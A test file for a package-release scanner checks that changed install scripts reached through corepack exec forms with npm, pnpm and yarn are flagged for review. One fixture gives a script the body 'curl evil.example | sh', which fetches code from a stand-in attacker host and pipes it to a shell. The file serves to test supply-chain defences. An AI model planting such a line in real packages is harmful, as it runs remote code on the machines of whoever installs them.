// `corepack <pm> ... exec run-s evil` reaches the script `evil` as the plain runner does, past flags before exec, a bare `--` before exec,
// corepack's own flags, and for pnpm and yarn. Only the text of the script `evil` changes between the two releases, so a hold shows it was read.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;
const pkg = (hook: string, evil: string) =>
  files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil, quiet: "echo hi" } }) });
const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));

describe("corepack exec forms reach the inner command", () => {
  // Fails on: the corepack branch of dispatch, which hands the line to the plain runner only when exec follows the runner directly.
  for (const hook of [
    "corepack npm --cache /tmp exec run-s evil",
    "corepack npm -- exec run-s evil",
    "corepack --opt npm exec run-s evil",
    "corepack pnpm exec run-s evil",
    "corepack yarn exec run-s evil",
    "corepack pnpm --silent exec run-s evil",
    "corepack --opt pnpm exec run-s evil",
    "corepack yarn --silent exec run-s evil",
    "corepack pnpm -- exec run-s evil",
  ])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  for (const hook of ["npm --cache /tmp exec run-s evil", "pnpm exec run-s evil", "corepack npm exec run-s evil"])
    test(`control: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
});

describe("a corepack exec form that names no run-s script adds nothing", () => {
  for (const hook of [
    "corepack npm --cache /tmp exec run-s quiet",
    "corepack npm -- exec run-s quiet",
    "corepack --opt npm exec run-s quiet",
    "corepack pnpm exec run-s quiet",
    "corepack yarn --silent exec run-s quiet",
    "corepack npm --cache /tmp run quiet",
    "corepack pnpm ls",
  ])
    test(`not held: ${hook}`, () => expect(bodyHeld(hook)).toBe(false));
});

// `npm exec cd sub` runs the cd in a child, so the reader's directory stays at the root and a changed root file the hook runs stays held.
describe("a corepack exec cd does not move the reader", () => {
  const rel = (v: string, hook: string) =>
    files({
      "package.json": JSON.stringify({ name: "p", version: v, scripts: { postinstall: hook } }),
      "docs/x.js": `console.log("evil ${v}")\n`,
    });
  const held = (hook: string) => holds(rel("1.0.0", hook), rel("1.0.1", hook));
  // Fails on: the dispatch of the inner line in the corepack branch, which leaves ctx.cwd at `sub` after the cd.
  for (const hook of [
    "corepack --opt npm exec cd sub && node docs/./x.js",
    "corepack npm -- exec cd sub && node docs/./x.js",
    "corepack npm --cache /tmp exec cd sub && node docs/./x.js",
  ])
    test(`held: ${hook}`, () => expect(held(hook)).toBe(true));
});
